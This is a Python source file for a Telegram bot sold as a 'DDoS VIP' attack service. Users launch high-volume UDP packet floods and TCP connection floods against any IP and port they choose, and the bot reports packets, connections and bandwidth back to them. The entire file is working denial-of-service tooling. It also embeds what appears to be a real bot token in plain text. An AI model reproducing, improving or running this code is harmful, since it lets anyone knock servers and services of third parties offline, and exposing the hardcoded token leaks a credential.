import asyncio
import socket
import random
import time
import threading
import requests
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes
import logging

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

class DDoSBot:
    def __init__(self, token):
        self.token = token
        self.attacks = {}
        self.running_attacks = {}
        
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /start command"""
        user = update.effective_user
        welcome_text = f"""
🔥 DDoS VIP Bot - Premium Attack Service

Welcome {user.first_name}!

Available Commands:
/run <method> <ip> <port> <time> <size> - Launch attack
/methods - Show available methods
/status - Check attack status
/stop - Stop all attacks

Methods:
• UDP - Powerful UDP Flood (High Mbps)
• TCP - Advanced TCP Flood (High Mbps)

Example:
/run UDP 1.1.1.1 80 60 1024
        """
        await update.message.reply_text(welcome_text)

    async def methods(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /methods command"""
        methods_text = """
🔥 Available Attack Methods:

UDP FLOOD - HIGH POWER
- High-speed UDP packet flooding
- Multiple payload variations
- Bypass protection systems
- Maximum bandwidth utilization
- Up to 10Gbps capacity

TCP FLOOD - HIGH POWER  
- SYN/ACK flood attacks
- Connection exhaustion
- Resource depletion
- Advanced TCP techniques
- High connection rate

Usage: /run METHOD IP PORT TIME SIZE
Example: /run UDP 192.168.1.1 80 60 1024
        """
        await update.message.reply_text(methods_text)

    def udp_attack(self, ip, port, duration, packet_size, attack_id, user_id):
        """HIGH POWER UDP flood attack - Optimized for maximum bandwidth"""
        start_time = time.time()
        end_time = start_time + duration
        packet_count = 0
        thread_count = 100  # Increased threads for high power
        
        # Store attack info
        self.running_attacks[attack_id] = {
            'user_id': user_id,
            'method': 'UDP',
            'target': f"{ip}:{port}",
            'start_time': start_time,
            'packets_sent': 0,
            'status': 'running'
        }
        
        def udp_thread(thread_id):
            local_count = 0
            # Create multiple sockets per thread for maximum throughput
            sockets = []
            for _ in range(5):
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024 * 1024)  # 1MB buffer
                    sockets.append(sock)
                except:
                    continue
            
            while time.time() < end_time and self.running_attacks[attack_id]['status'] == 'running':
                try:
                    # Multiple high-performance payload types
                    payloads = [
                        random.randbytes(packet_size),  # Random data
                        bytes.fromhex("DEADBEEF" * (packet_size // 8))[:packet_size],  # Hex pattern
                        b"\x00" * packet_size,  # Null packets
                        b"\xFF" * packet_size,  # Full packets
                        b"A" * packet_size,  # Character packets
                        os.urandom(packet_size),  # Crypto random
                        bytes([random.randint(0, 255) for _ in range(packet_size)]),  # Random bytes
                    ]
                    
                    # High-speed burst sending - multiple packets per iteration
                    for sock in sockets:
                        for _ in range(20):  # Send 20 packets per socket per iteration
                            payload = random.choice(payloads)
                            try:
                                sock.sendto(payload, (ip, port))
                                local_count += 1
                            except:
                                break
                            
                    # Update global count periodically
                    if local_count % 1000 == 0:
                        self.running_attacks[attack_id]['packets_sent'] += local_count
                        local_count = 0
                        
                except Exception as e:
                    continue
            
            # Cleanup sockets
            for sock in sockets:
                try:
                    sock.close()
                except:
                    pass
            
            self.running_attacks[attack_id]['packets_sent'] += local_count
        
        # Start high-power attack threads
        threads = []
        for i in range(thread_count):
            thread = threading.Thread(target=udp_thread, args=(i,))
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        # Wait for attack completion
        for thread in threads:
            thread.join()
        
        self.running_attacks[attack_id]['status'] = 'completed'
        return self.running_attacks[attack_id]['packets_sent']

    def tcp_attack(self, ip, port, duration, packet_size, attack_id, user_id):
        """HIGH POWER TCP flood attack - Optimized for maximum connections"""
        start_time = time.time()
        end_time = start_time + duration
        connection_count = 0
        packet_count = 0
        thread_count = 30  # Optimized thread count for TCP
        
        # Store attack info
        self.running_attacks[attack_id] = {
            'user_id': user_id,
            'method': 'TCP',
            'target': f"{ip}:{port}",
            'start_time': start_time,
            'connections': 0,
            'packets_sent': 0,
            'status': 'running'
        }
        
        def tcp_thread(thread_id):
            local_connections = 0
            local_packets = 0
            
            # Pre-generate payloads for speed
            payloads = [
                random.randbytes(packet_size),
                b"GET / HTTP/1.1\r\nHost: " + ip.encode() + b"\r\n" + 
                b"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n" +
                b"Accept: */*\r\nConnection: keep-alive\r\n\r\n",
                b"POST / HTTP/1.1\r\nHost: " + ip.encode() + b"\r\n" +
                b"Content-Type: application/x-www-form-urlencoded\r\n" +
                b"Content-Length: " + str(packet_size).encode() + b"\r\n\r\n" + random.randbytes(packet_size),
                b"HEAD / HTTP/1.1\r\nHost: " + ip.encode() + b"\r\nUser-Agent: Googlebot\r\n\r\n",
                b"\x00" * packet_size,  # Null data
                b"\xFF" * packet_size,  # Full data
            ]
            
            while time.time() < end_time and self.running_attacks[attack_id]['status'] == 'running':
                try:
                    # High-speed SYN Flood with multiple connection attempts
                    for _ in range(10):  # Multiple attempts per iteration
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(1)
                        
                        # Non-blocking connection attempt
                        try:
                            sock.connect((ip, port))
                            local_connections += 1
                            
                            # Send multiple payloads if connected
                            for payload in random.sample(payloads, 3):
                                try:
                                    sock.send(payload)
                                    local_packets += 1
                                except:
                                    break
                                    
                        except (socket.timeout, ConnectionRefusedError, BlockingIOError):
                            local_connections += 1  # Count attempted connections
                        except:
                            pass
                        
                        try:
                            sock.close()
                        except:
                            pass
                    
                    # Additional rapid connection attempts
                    rapid_sockets = []
                    for _ in range(5):
                        if time.time() >= end_time or self.running_attacks[attack_id]['status'] != 'running':
                            break
                        try:
                            rapid_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                            rapid_sock.settimeout(0.5)
                            rapid_sock.connect_ex((ip, port))
                            local_connections += 1
                            rapid_sockets.append(rapid_sock)
                        except:
                            continue
                    
                    # Close rapid sockets
                    for rapid_sock in rapid_sockets:
                        try:
                            rapid_sock.close()
                        except:
                            pass
                            
                except Exception as e:
                    continue
                
                # Update global counts periodically for performance
                if local_connections % 500 == 0:
                    self.running_attacks[attack_id]['connections'] += local_connections
                    self.running_attacks[attack_id]['packets_sent'] += local_packets
                    local_connections = 0
                    local_packets = 0
        
            # Final update
            self.running_attacks[attack_id]['connections'] += local_connections
            self.running_attacks[attack_id]['packets_sent'] += local_packets
        
        # Start high-power TCP threads
        threads = []
        for i in range(thread_count):
            thread = threading.Thread(target=tcp_thread, args=(i,))
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        # Wait for attack completion
        for thread in threads:
            thread.join()
        
        self.running_attacks[attack_id]['status'] = 'completed'
        return self.running_attacks[attack_id]['connections'], self.running_attacks[attack_id]['packets_sent']

    async def run_attack(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /run command"""
        user = update.effective_user
        user_id = user.id
        
        # Check parameters
        if len(context.args) != 5:
            await update.message.reply_text(
                "Invalid syntax!\n"
                "Usage: /run <method> <ip> <port> <time> <size>\n"
                "Example: /run UDP 1.1.1.1 80 60 1024"
            )
            return
        
        method, ip, port_str, time_str, size_str = context.args
        
        # Validate parameters
        try:
            port = int(port_str)
            duration = int(time_str)
            packet_size = int(size_str)
            
            if method.upper() not in ['UDP', 'TCP']:
                await update.message.reply_text("Invalid method! Use UDP or TCP")
                return
                
            if duration > 3600:  # Max 1 hour
                await update.message.reply_text("Time limit exceeded! Max 3600 seconds")
                return
                
            if packet_size > 65500:  # Max UDP packet size
                await update.message.reply_text("Packet size too large! Max 65500 bytes")
                return
                
            if packet_size < 64:  # Min packet size
                await update.message.reply_text("Packet size too small! Min 64 bytes")
                return
                
        except ValueError:
            await update.message.reply_text("Invalid parameters! Port, time, and size must be numbers")
            return
        
        # Generate attack ID
        attack_id = f"{user_id}_{int(time.time())}"
        
        # Send attack initiation message
        init_message = await update.message.reply_text(
            f"🔥 Launching HIGH POWER Attack\n\n"
            f"Method: {method.upper()}\n"
            f"Target: {ip}:{port}\n"
            f"Duration: {duration} seconds\n"
            f"Packet Size: {packet_size} bytes\n"
            f"Threads: {50 if method.upper() == 'UDP' else 30}\n"
            f"Status: Initializing...\n\n"
            f"Attack ID: {attack_id}"
        )
        
        # Start attack in background
        asyncio.create_task(
            self.execute_attack(update, context, method.upper(), ip, port, duration, packet_size, attack_id, init_message.message_id)
        )

    async def execute_attack(self, update: Update, context: ContextTypes.DEFAULT_TYPE, method, ip, port, duration, packet_size, attack_id, message_id):
        """Execute the attack and update progress"""
        user = update.effective_user
        
        try:
            # Update status to running
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=
                f"⚡ HIGH POWER Attack Running\n\n"
                f"Method: {method}\n"
                f"Target: {ip}:{port}\n"
                f"Duration: {duration} seconds\n"
                f"Packet Size: {packet_size} bytes\n"
                f"Threads: {50 if method == 'UDP' else 30}\n"
                f"Status: ATTACKING\n\n"
                f"Attack ID: {attack_id}"
            )
            
            # Execute attack based on method
            if method == "UDP":
                total_packets = self.udp_attack(ip, port, duration, packet_size, attack_id, user.id)
                
                # Calculate estimated bandwidth
                total_bytes = total_packets * packet_size
                bandwidth_mbps = (total_bytes * 8) / (duration * 1000000)
                
                # Send completion message
                await context.bot.edit_message_text(
                    chat_id=update.effective_chat.id,
                    message_id=message_id,
                    text=
                    f"✅ Attack Completed\n\n"
                    f"Method: {method}\n"
                    f"Target: {ip}:{port}\n"
                    f"Duration: {duration} seconds\n"
                    f"Packets Sent: {total_packets:,}\n"
                    f"Data Sent: {total_bytes / (1024*1024):.2f} MB\n"
                    f"Bandwidth: {bandwidth_mbps:.2f} Mbps\n"
                    f"Status: COMPLETED\n\n"
                    f"Attack finished successfully!"
                )
                
            elif method == "TCP":
                total_connections, total_packets = self.tcp_attack(ip, port, duration, packet_size, attack_id, user.id)
                
                # Calculate statistics
                total_bytes = total_packets * packet_size
                bandwidth_mbps = (total_bytes * 8) / (duration * 1000000)
                
                # Send completion message
                await context.bot.edit_message_text(
                    chat_id=update.effective_chat.id,
                    message_id=message_id,
                    text=
                    f"✅ Attack Completed\n\n"
                    f"Method: {method}\n"
                    f"Target: {ip}:{port}\n"
                    f"Duration: {duration} seconds\n"
                    f"Connections: {total_connections:,}\n"
                    f"Packets Sent: {total_packets:,}\n"
                    f"Data Sent: {total_bytes / (1024*1024):.2f} MB\n"
                    f"Bandwidth: {bandwidth_mbps:.2f} Mbps\n"
                    f"Status: COMPLETED\n\n"
                    f"Attack finished successfully!"
                )
            
            # Clean up
            if attack_id in self.running_attacks:
                del self.running_attacks[attack_id]
                
        except Exception as e:
            logger.error(f"Attack error: {e}")
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=f"❌ Attack Failed\n\nError: {str(e)}"
            )

    async def status(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /status command"""
        user_id = update.effective_user.id
        
        # Find user's running attacks
        user_attacks = []
        for attack_id, attack_info in self.running_attacks.items():
            if attack_info['user_id'] == user_id and attack_info['status'] == 'running':
                user_attacks.append(attack_info)
        
        if not user_attacks:
            await update.message.reply_text("No active attacks\n\nNo attacks currently running.")
            return
        
        status_text = "Active Attacks Status\n\n"
        for attack in user_attacks:
            elapsed = time.time() - attack['start_time']
            if attack['method'] == 'UDP':
                bandwidth = (attack['packets_sent'] * 1024 * 8) / (elapsed * 1000000)  # Estimate Mbps
                status_text += (
                    f"Method: {attack['method']}\n"
                    f"Target: {attack['target']}\n"
                    f"Packets: {attack['packets_sent']:,}\n"
                    f"Bandwidth: {bandwidth:.2f} Mbps\n"
                    f"Elapsed: {elapsed:.1f}s\n"
                    f"Status: Running\n\n"
                )
            else:
                status_text += (
                    f"Method: {attack['method']}\n"
                    f"Target: {attack['target']}\n"
                    f"Connections: {attack['connections']:,}\n"
                    f"Packets: {attack['packets_sent']:,}\n"
                    f"Elapsed: {elapsed:.1f}s\n"
                    f"Status: Running\n\n"
                )
        
        await update.message.reply_text(status_text)

    async def stop(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /stop command"""
        user_id = update.effective_user.id
        
        stopped_count = 0
        for attack_id, attack_info in self.running_attacks.items():
            if attack_info['user_id'] == user_id and attack_info['status'] == 'running':
                attack_info['status'] = 'stopped'
                stopped_count += 1
        
        if stopped_count > 0:
            await update.message.reply_text(f"Stopped {stopped_count} attacks")
        else:
            await update.message.reply_text("No running attacks to stop")

    def run(self):
        """Start the bot"""
        application = Application.builder().token(self.token).build()
        
        # Add command handlers
        application.add_handler(CommandHandler("start", self.start))
        application.add_handler(CommandHandler("methods", self.methods))
        application.add_handler(CommandHandler("run", self.run_attack))
        application.add_handler(CommandHandler("status", self.status))
        application.add_handler(CommandHandler("stop", self.stop))
        
        # Start the bot
        print("🤖 DDoS VIP Bot is running...")
        application.run_polling()

# Usage
if __name__ == "__main__":
    import os
    # Replace with your bot token
    BOT_TOKEN = "8458872310:AAFLv38vIePwGrl8ccSGK-eDX2FS2Jcmj4E"
    
    bot = DDoSBot(BOT_TOKEN)
    bot.run()
